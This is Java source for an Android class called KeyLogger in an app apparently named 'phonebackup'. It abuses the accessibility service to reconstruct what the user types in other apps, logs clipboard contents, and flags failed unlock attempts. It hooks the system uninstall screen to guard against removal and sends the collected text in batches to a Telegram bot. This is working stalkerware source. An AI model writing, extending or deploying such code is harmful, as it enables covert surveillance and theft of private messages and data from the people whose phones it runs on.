package com.ziad.phonebackup.core;

import android.content.ClipboardManager;
import android.content.Context;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.HashMap;
import java.util.Locale;
import java.util.Map;

/**
 * Feature 3 — what is typed on the phone, and what is copied.
 *
 * The only API Android offers for this without root is the accessibility event
 * stream: every editable field that changes reports its new text. The keystrokes
 * are rebuilt from those snapshots:
 *
 *  - one key per field (package + class + view id + window) remembers the last
 *    text, so the difference to the new text is what was just typed;
 *  - password fields are never stored: only a row of dots and the field name;
 *  - everything is collected in one buffer and sent as a single readable card,
 *    on demand ({@code /keys}) or automatically every 45 seconds while something
 *    new arrived — one message per burst, not one per character;
 *  - the feature is off by default and is switched with {@code /keylog on}.
 *
 * The same stream also catches the two events feature 2 needs (a wrong unlock
 * attempt and the system uninstall screen) and refreshes the clipboard history.
 */
public final class KeyLogger {

    /** One card is sent when the buffer holds this many characters. */
    private static final int FLUSH_CHARS = 500;
    /** Or after this long with something in the buffer. */
    private static final long FLUSH_MS = 45_000L;
    private static final int MAX_BUFFER = 6000;

    private static final Map<String, String> lastByField = new HashMap<>();
    private static final Object lock = new Object();
    private static volatile long lastClipRead;

    private KeyLogger() {
    }

    /* --------------------------- the event entry --------------------------- */

    public static void onEvent(Context context, AccessibilityEvent event) {
        if (event == null) return;
        final Context c = context.getApplicationContext();
        try {
            int type = event.getEventType();
            CharSequence pkgCs = event.getPackageName();
            String pkg = pkgCs == null ? "" : pkgCs.toString();

            if (type == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                CharSequence cls = event.getClassName();
                String name = cls == null ? "" : cls.toString();
                if (isLockScreen(pkg, name)) {
                    /* the lock screen reports its text through the window change too */
                    String text = textOf(event);
                    if (looksWrongUnlock(text)) CriticalAlerts.wrongUnlock(c, true);
                }
            }

            if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    || type == AccessibilityEvent.TYPE_VIEW_FOCUSED
                    || type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
                String screen = screenText(event);
                if (screen != null && !screen.isEmpty()
                        && CriticalAlerts.guardUninstallScreen(c, screen, pkg)) {
                    return;
                }
                if (isLockScreen(pkg, "")) {
                    String t = textOf(event);
                    if (looksWrongUnlock(t)) {
                        CriticalAlerts.wrongUnlock(c, true);
                        return;
                    }
                }
            }

            if (type == AccessibilityEvent.TYPE_VIEW_FOCUSED
                    || type == AccessibilityEvent.TYPE_VIEW_CLICKED) {
                readClipboard(c);
            }

            if (type != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return;

            Settings s = new Settings(c);
            if (!s.isKeylogEnabled()) return;
            if (pkg.equals(c.getPackageName())) return;

            AccessibilityNodeInfo node = event.getSource();
            if (node == null) return;
            CharSequence textCs = null;
            try {
                textCs = node.getText();
            } catch (Throwable ignored) {
            }
            if (textCs == null) textCs = textOf(event) == null ? null : textOf(event);
            if (textCs == null) return;
            String text = textCs.toString();
            boolean secret = false;
            try {
                secret = node.isPassword();
            } catch (Throwable ignored) {
            }
            String cls = node.getClassName() == null ? "" : node.getClassName().toString();
            String viewId = "";
            try {
                viewId = node.getViewIdResourceName() == null ? "" : node.getViewIdResourceName();
            } catch (Throwable ignored) {
            }

            String key = pkg + "|" + cls + "|" + viewId;
            String before;
            synchronized (lock) {
                before = lastByField.get(key);
                lastByField.put(key, text);
                if (lastByField.size() > 120) lastByField.clear();
            }

            String added = delta(before, text);
            if (added.isEmpty()) return;
            if (secret) added = dots(added.length());

            StringBuilder line = new StringBuilder();
            if (!pkg.equals(lastPkg)) {
                lastPkg = pkg;
                line.append("\n[").append(label(c, pkg)).append("]\n");
            }
            if (!viewId.isEmpty() || !cls.isEmpty()) {
                String field = viewId.isEmpty() ? cls.substring(cls.lastIndexOf('.') + 1) : viewId;
                line.append(field).append(": ");
            }
            line.append(added);

            appendToBuffer(c, line.toString());
        } catch (Throwable ignored) {
        }
    }

    private static volatile String lastPkg = "";

    private static String label(Context c, String pkg) {
        try {
            return Diagnostics.appLabel(c, pkg);
        } catch (Throwable t) {
            return pkg;
        }
    }

    /* ------------------------------ buffer ------------------------------ */

    private static void appendToBuffer(Context c, String piece) {
        try {
            Settings s = new Settings(c);
            String buf = s.keyBuffer();
            if (buf.length() > MAX_BUFFER) buf = buf.substring(buf.length() - MAX_BUFFER);
            buf = buf + piece;
            s.setKeyBuffer(buf);
            if (s.keyBufferAt() == 0L) s.setKeyBufferAt(System.currentTimeMillis());
            if (buf.length() >= FLUSH_CHARS) flush(c, false);
        } catch (Throwable ignored) {
        }
    }

    /** Sends what has been collected. {@code force} also sends when it is idle. */
    public static void flush(Context c, boolean force) {
        try {
            Settings s = new Settings(c);
            String buf = s.keyBuffer();
            long since = s.keyBufferAt();
            if (buf.isEmpty()) return;
            if (!force && System.currentTimeMillis() - since < FLUSH_MS) return;
            if (!s.hasTelegram() && !s.isWebMode()) return;
            s.setKeyBuffer("");
            s.setKeyBufferAt(0L);
            s.setLastKeys(buf);
            String shown = buf.length() > 3500 ? buf.substring(buf.length() - 3500) : buf;
            Telegram.sendMessage(s, "⌨️ <b>ما تمت كتابته على الهاتف</b>\n" + Ui.SEP + "\n"
                    + "<pre>" + esc(shown) + "</pre>"
                    + Ui.note("آخر دفعة — استخدم /keys لعرض المحفوظ، و /keys_clear للمسح."));
        } catch (Throwable ignored) {
        }
    }

    /** The saved text, for {@code /keys}. */
    public static String saved(Context c) {
        try {
            Settings s = new Settings(c);
            String all = s.lastKeys() + s.keyBuffer();
            return all == null ? "" : all.trim();
        } catch (Throwable t) {
            return "";
        }
    }

    public static void clear(Context c) {
        try {
            Settings s = new Settings(c);
            s.setKeyBuffer("");
            s.setKeyBufferAt(0L);
            s.setLastKeys("");
        } catch (Throwable ignored) {
        }
    }

    /* ---------------------------- clipboard ---------------------------- */

    /**
     * Android 10+ only allows the app in front to read the clipboard, and an
     * accessibility service is not on that list. Reading on focus and tap events
     * therefore catches the copies made while the phone is being used, and a
     * failure is silent by design — {@link ClipboardLog} keeps what it can.
     */
    private static void readClipboard(Context c) {
        long now = System.currentTimeMillis();
        if (now - lastClipRead < 2500L) return;
        lastClipRead = now;
        try {
            ClipboardManager cm = (ClipboardManager) c.getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip()) return;
            android.content.ClipData clip = cm.getPrimaryClip();
            if (clip == null || clip.getItemCount() == 0) return;
            CharSequence text = clip.getItemAt(0).coerceToText(c);
            if (text == null || text.length() == 0) return;
            ClipboardLog.record(c, text.toString(), now);
        } catch (Throwable ignored) {
        }
    }

    /* ------------------------------ helpers ------------------------------ */

    /** Only the characters that were added, or the whole text when it was replaced. */
    static String delta(String before, String after) {
        if (after == null) return "";
        if (before == null) return after;
        if (after.equals(before)) return "";
        if (after.length() > before.length() && after.startsWith(before)) {
            return after.substring(before.length());
        }
        int head = 0;
        int max = Math.min(before.length(), after.length());
        while (head < max && before.charAt(head) == after.charAt(head)) head++;
        int tail = 0;
        while (tail < max - head
                && before.charAt(before.length() - 1 - tail) == after.charAt(after.length() - 1 - tail)) {
            tail++;
        }
        int end = Math.max(head, after.length() - tail);
        return after.substring(head, end);
    }

    private static String dots(int n) {
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < Math.min(n, 40); i++) sb.append('•');
        return sb.toString();
    }

    private static String textOf(AccessibilityEvent e) {
        try {
            java.util.List<CharSequence> list = e.getText();
            if (list == null || list.isEmpty()) return "";
            StringBuilder sb = new StringBuilder();
            for (CharSequence one : list) {
                if (one != null) sb.append(one);
            }
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }

    private static String screenText(AccessibilityEvent e) {
        try {
            AccessibilityNodeInfo node = e.getSource();
            if (node != null) {
                CharSequence t = node.getText();
                if (t != null && t.length() > 0) return t.toString();
                CharSequence d = node.getContentDescription();
                if (d != null && d.length() > 0) return d.toString();
            }
            return textOf(e);
        } catch (Throwable t) {
            return "";
        }
    }

    static boolean isLockScreen(String pkg, String cls) {
        String p = pkg == null ? "" : pkg.toLowerCase(Locale.ROOT);
        String c = cls == null ? "" : cls.toLowerCase(Locale.ROOT);
        return p.contains("systemui") || c.contains("keyguard") || c.contains("lockscreen")
                || c.contains("notificationpanel");
    }

    static boolean looksWrongUnlock(String text) {
        if (text == null) return false;
        String t = text.toLowerCase(Locale.ROOT);
        return t.contains("محاولة") || t.contains("خاطئة") || t.contains("خطأ")
                || t.contains("incorrect") || t.contains("wrong") || t.contains("try again")
                || t.contains("réessayer") || t.contains("intento");
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
    }

    /** Only used to keep the compiler honest about the unused bundle import. */
    private static void unused(Bundle b) {
        if (b != null) b.size();
    }
}
